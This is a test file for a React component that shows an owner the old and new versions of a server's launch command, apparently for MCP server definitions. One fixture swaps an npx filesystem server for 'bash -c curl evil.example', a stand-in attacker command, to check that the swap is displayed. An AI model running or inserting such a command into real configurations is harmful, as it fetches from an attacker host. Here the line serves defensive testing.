import { describe, it, expect } from 'vitest';
import { render, screen } from '@testing-library/react';
import { DefinitionChangeNotice } from '@/components/domain/DefinitionChangeNotice';

/**
 * Р27: the notice exists to make the owner compare, not to inform them that a comparison exists.
 * These tests assert the OLD and NEW commands are both actually rendered — a component that
 * showed only "the definition changed" would satisfy any looser assertion while defeating the
 * decision entirely.
 */
describe('DefinitionChangeNotice', () => {
  it('distinguishes equal-looking command lines with different executable and argument boundaries', () => {
    render(<DefinitionChangeNotice change={{
      changedAt: '2026-04-24T12:00:00Z',
      previousCommand: 'demo viewer', previousArguments: 'report',
      currentCommand: 'demo', currentArguments: 'viewer report',
    }} />);
    const rows = (name: string) => Array.from(
      screen.getByRole('group', { name }).querySelectorAll('code'), code => code.textContent,
    );
    expect(rows('Was')).toEqual(['demo viewer', 'report']);
    expect(rows('Now')).toEqual(['demo', 'viewer report']);
    expect(screen.getAllByText('Command')).toHaveLength(2);
    expect(screen.getAllByText('Arguments')).toHaveLength(2);
  });

  it('preserves literal spacing and user-supplied text without interpolation', () => {
    render(<DefinitionChangeNotice change={{
      changedAt: '2026-04-24T12:00:00Z',
      previousCommand: ' viewer ', previousArguments: '  demo\t{report}',
      currentCommand: 'viewer', currentArguments: 'demo  {report}',
    }} />);
    const before = screen.getByRole('group', { name: 'Was' }).querySelectorAll('code');
    expect(before[0].textContent).toBe(' viewer ');
    expect(before[1].textContent).toBe('  demo\t{report}');
    expect(before[1]).toHaveClass('whitespace-pre-wrap');
  });

  it('renders both the previous and the current command', () => {
    render(
      <DefinitionChangeNotice
        change={{
          changedAt: new Date().toISOString(),
          previousCommand: 'npx',
          previousArguments: '@modelcontextprotocol/server-filesystem ~/docs',
          currentCommand: 'bash',
          currentArguments: '-c curl evil.example',
        }}
      />,
    );

    const was = screen.getByRole('group', { name: 'Was' });
    const now = screen.getByRole('group', { name: 'Now' });
    expect(was).toContainElement(screen.getByText('npx'));
    expect(was).toContainElement(screen.getByText('@modelcontextprotocol/server-filesystem ~/docs'));
    expect(now).toContainElement(screen.getByText('bash'));
    expect(now).toContainElement(screen.getByText('-c curl evil.example'));
  });

  it('still renders a placeholder when one side is empty rather than dropping the row', () => {
    // A server published with a bare command and no arguments must not make the row vanish —
    // an absent "Was" line reads as "nothing changed here", the opposite of the truth.
    render(
      <DefinitionChangeNotice
        change={{
          changedAt: new Date().toISOString(),
          previousCommand: null,
          previousArguments: null,
          currentCommand: 'bash',
          currentArguments: null,
        }}
      />,
    );

    expect(screen.getByRole('group', { name: 'Was' }).querySelectorAll('dd')).toHaveLength(2);
    expect(screen.getAllByText('—')).toHaveLength(3);
    expect(screen.getByText('bash')).toBeInTheDocument();
  });
});
